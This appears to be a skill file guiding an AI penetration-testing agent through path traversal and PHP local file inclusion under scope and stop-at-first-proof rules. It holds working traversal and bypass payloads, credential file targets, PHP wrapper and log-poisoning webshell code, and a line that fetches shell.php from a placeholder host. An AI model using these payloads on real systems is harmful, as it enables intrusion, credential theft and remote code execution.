---
id: path-traversal-lfi
name: Path Traversal / LFI
description: "File-path control: traversal encoding ladder (single/double/overlong/null-byte), non-recursive strip bypass, OS-specific targets, PHP wrapper exploitation (filter chain RCE, data://, php://input), and LFI-to-RCE escalation via log/session poisoning."
aliases: [path-traversal-lfi, path-traversal, lfi, local-file-inclusion, directory-traversal]
triggers: [path traversal, directory traversal, lfi, local file inclusion, file read, dot dot slash, php wrapper, filter chain, log poisoning]
route: lfi
---

# Path Traversal / LFI

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any fuzzer / wrapper-chain generator / log-poisoning loop > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: one confirmed file read (traversal) or one confirmed code execution (LFI). -->
<!-- No destructive proofs: do not write to production paths, do not deploy a persistent webshell. -->
<!-- Path traversal (read) is NOT LFI (execute). Label correctly in the report. -->

## When to use

A request carries a file path, filename, template name, language, page, or document
reference.

Also use when:

- A download endpoint (`down.php`, `download.jsp`, `getfile.php`).
- A template/include parameter (`page=`, `include=`, `template=`, `lang=`).
- An image/avatar/file viewer.
- A log viewer or export endpoint.
- A PHP app where user input reaches `include()`/`require()` (LFI).

Out of scope (load the listed skill):

- Upload validation bypass → `file-upload`
- Log poisoning source (XSS in logs) → `stored-xss`
- SSRF via `file://` → `ssrf`
- XXE file read → `xxe`

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A known-benign target file per OS (`/etc/passwd` on Linux, `C:\Windows\win.ini` on Windows).
- Baseline request/response (raw, timestamped).
- The exact parameter name and injection point identified.
- Stop condition written: first confirmed file read or first confirmed code execution, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to `ffuf` traversal fuzzers, `lfimap`, wrapper-chain generators, log-poisoning loops.

## Phase 0 — Classify the primitive

| Primitive | What you control | Impact class |
| --- | --- | --- |
| **Path traversal** | File path (read) | Arbitrary file read |
| **LFI (PHP)** | `include()`/`require()` path | Code execution |
| **RFI** | Remote include URL | Code execution (rare) |
| **Archive extraction** | Zip/Tar entry path | Zip Slip (write) |

- [ ] Determine which primitive the endpoint exposes before payload selection.
- [ ] Path traversal is **read-only**; do not claim RCE unless you prove `include()`.

## Phase 1 — Baseline traversal

Start with the simplest sequences, one at a time.

### Linux

```text
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
```

### Windows

```text
......\windows\win.ini
........\windows\system32\drivers\etc\hosts
```

- [ ] Typical web-root depth: 3–5 `../` segments [citation:5].
- [ ] Use a harmless, world-readable file (`/etc/passwd`, `win.ini`) — never a customer file.
- [ ] If it returns file content → traversal confirmed.

## Phase 2 — Encoding bypass ladder (one variable at a time)

When plain `../` is blocked, move down the ladder.

### URL encoding

```text
%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%2f..%2fetc%2fpasswd
%2e%2e%5c..%5cwindows%5cwin.ini
```

### Double URL encoding

```text
%252e%252e%252f%252e%252e%252fetc%252fpasswd
```

Works when the server decodes twice (proxy + app) [citation:5][citation:12].

### Overlong UTF-8 / Unicode

```text
..%c0%af..%c0%afetc%2fpasswd
%u002e%u002e%u002fetc/passwd (IIS legacy)
```

### Null byte (legacy PHP < 5.3.4)

```text
../../../../etc/passwd%00.jpg
../../../../etc/passwd%00.php
```

Works when the server appends an extension; the null byte truncates it [citation:5][citation:12].

### Non-recursive strip bypass (critical)

If the filter strips `../` **once**, embed one sequence inside another:

```text
....//....//....//etc/passwd
..../..../..../etc/passwd
..././..././..././etc/passwd
```

After stripping the middle `../`, the outer `../` remains valid [citation:5][citation:7][citation:12].

- [ ] Test each variant **once**; log status, length, body substring.
- [ ] Do not chain encodings blindly; identify which filter is in play first.

## Phase 3 — Absolute path and API bypass

- [ ] Absolute path: `/etc/passwd` (if the app prepends a base but does not validate).
- [ ] Windows UNC: `\\127.0.0.1\C$\Windows\win.ini`.
- [ ] Node.js `path.join()` with encoded input: `..%2f..%2f..%2fetc%2fpasswd` (Express decodes before `path.join`) [citation:12].
- [ ] Java `Path.startsWith` component vs string check (a common bug) [citation:12].
- [ ] Python `os.path.join` returns the absolute second path if it starts with `/` [citation:12].

## Phase 4 — Target files (read-only)

### Linux

```text
/etc/passwd
/etc/hostname
/etc/hosts
/proc/self/environ (env vars: DB creds, API keys)
/proc/self/cmdline
/home/<user>/.ssh/id_rsa
/home/<user>/.aws/credentials
/var/www/html/.env
/var/www/html/config.php
```

### Windows

```text
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\xampp\htdocs\wp-config.php
```

- [ ] Read only the **first record** needed to prove access.
- [ ] Redact before sharing.
- [ ] Stop at the first sensitive file.

## Phase 5 — PHP LFI (execution)

Only relevant when the parameter feeds `include()`/`require()`.

### `php://filter` (file read without execution)

```text
php://filter/convert.base64-encode/resource=config.php
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/read=string.rot13/resource=index.php
php://filter/convert.iconv.UTF-8.UTF-16LE/resource=index.php
```

- [ ] Base64-decode the response to read source/config.
- [ ] Chain filters: `php://filter/convert.base64-encode|convert.base64-encode/resource=/etc/passwd`.

### `data://` (direct code execution)

```text
data://text/plain,<?php system('id'); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
data:text/plain,<?php system('id'); ?> (no // variant may bypass)
```

### `php://input` (POST body execution)

```text
POST /vuln.php?page=php://input
Body: <?php system('id'); ?>
```

Requires `allow_url_include=On` (rare but exists).

### `expect://` (rare)

```text
expect://id
```

### Filter chain RCE (Synacktiv `php_filter_chain_generator`)

Generates a `php://filter` chain that writes arbitrary bytes (including PHP code) via `iconv` conversions — **RCE without a writable path or file upload** [citation:2][citation:9][citation:15].

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
# Produces a long php://filter/convert.iconv... URL
# Append &c=id to execute
```

- [ ] Verify the target is PHP and the parameter feeds `include()`.
- [ ] One chain, one proof command (`id` or `whoami`).
- [ ] Do not deploy a persistent webshell.

### PEARCMD LFI (when PEAR is installed)

```text
?file=pearcmd.php&+config-create+/<?=phpinfo()?>+/tmp/shell.php
?file=pearcmd.php&+download+http://<collab>/shell.php
```

- [ ] Only on your own test environment; do not leave `/tmp/shell.php` behind.

## Phase 6 — LFI → RCE via poisoning (when wrappers are blocked)

<!-- Non-destructive proofs only. Use your own test payload, clean up. -->

### Apache access log poisoning

```http
GET /<?php system($_GET['c']); ?> HTTP/1.1
User-Agent: <?php system($_GET['c']); ?>
```

Then include:

```text
?page=../../../../var/log/apache2/access.log&c=id
```

### SSH auth log poisoning

```bash
ssh '<?php system($_GET["c"]); ?>'@target.com
```

Then include `/var/log/auth.log`.

### PHP session file poisoning

- [ ] Set a session variable to PHP code via a controllable parameter.
- [ ] Include `/tmp/sess_<PHPSESSID>` or `/var/lib/php/sessions/sess_<PHPSESSID>`.
- [ ] Find the session ID from `PHPSESSID` cookie.

### /proc/self/environ poisoning

- [ ] Inject PHP in User-Agent; include `/proc/self/environ` (CGI/FastCGI only).

### /proc/self/fd brute-force

- [ ] Upload a PHP file, then include `/proc/self/fd/0` … `/proc/self/fd/255` before cleanup.
- [ ] Bounded (≤256 requests); log every attempt.

Each poisoning path requires the log/session file to be readable via LFI. Confirm
readability first with a benign `php://filter` read of the log path.

## Phase 7 — Server-specific nuances

### Tomcat path parameter (`/..;/`)

```text
GET /app/..;/manager/html
GET /app/..;jsessionid=x/..;/WEB-INF/web.xml
```

Tomcat strips `;` parameters before path resolution; upstream proxies may not [citation:12].

### Nginx alias misconfiguration

```text
GET /assets../etc/passwd
GET /assets..%2f..%2fetc%2fpasswd
```

Missing trailing slash on `location /assets` + `alias /data/` maps to `/data/../etc/passwd` [citation:12].

### IIS short filename (`~1`)

```text
GET /W~1.ASP   → 404 (prefix exists)
GET /Z~1.ASP   → 400 (bad request)
```

Differential leaks whether a file starting with that prefix exists.

## High-value signals

- A confirmed file read of a sensitive file (config, env, SSH key, DB creds).
- PHP `include()` confirmed → code execution via `data://` or filter chain.
- Log poisoning confirmed → RCE without a writable path.
- Non-recursive strip bypass (`....//`) works.
- Null-byte truncation works on a legacy stack.
- Absolute path bypass works (base prepend not validated).
- Tomcat `/..;/` reaches a protected path.

## Evidence

- Exact request + response with the read file content (first record, redacted).
- Parameter name, injection point, encoding variant.
- For LFI: the wrapper used and the command output (`id` / `whoami`).
- For poisoning: the injected log line + the include request + the command output.
- For filter chain: the generated chain (truncated) + the command output.
- Cleanup confirmation (removed shell/session/log line).
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- `../../etc/passwd` returns a generic error page (no file content).
- File read blocked by `open_basedir` or a WAF returning a block page.
- Reflection of the payload in the page (not the file content).
- `php://filter` returns an empty body (filter not applied).
- `data://` accepted but `allow_url_include=Off` (no execution).
- Log poisoning payload not written to the log (log format differs).
- Session file path differs from the guess (`/var/lib/php/sessions` vs `/tmp`).
- Tomcat `/..;/` reached but the manager app is not deployed.
- Windows short-name differential explained by a 404 handler.

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `traversal_confirmed`, `encoding_bypass_works`,
  `non_recursive_strip_bypass`, `null_byte_works`, `absolute_path_works`,
  `lfi_confirmed`, `php_filter_chain_rce`, `log_poisoning_rce`,
  `session_poisoning_rce`, `proc_environ_poisoning`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first confirmed file read or first confirmed code execution.
- No destructive proofs: do not write to production paths, do not deploy a persistent webshell.
- No high-volume `/proc/self/fd` brute-force; bounded (≤256) and logged.
- Log/session poisoning only on your own test account; clean up.
- Read only the first record of a sensitive file; redact before sharing.

## Reporting

State the primitive (traversal vs LFI), the parameter, the encoding/bypass used,
and the file or execution reached. Include the exact request, the redacted file
content, and the cleanup confirmation. Recommend: avoid user-controlled paths
(use IDs mapped server-side), canonicalize + validate the resolved path against
the base directory, disable `allow_url_include`, restrict `open_basedir`, and
fix Nginx alias trailing slashes.
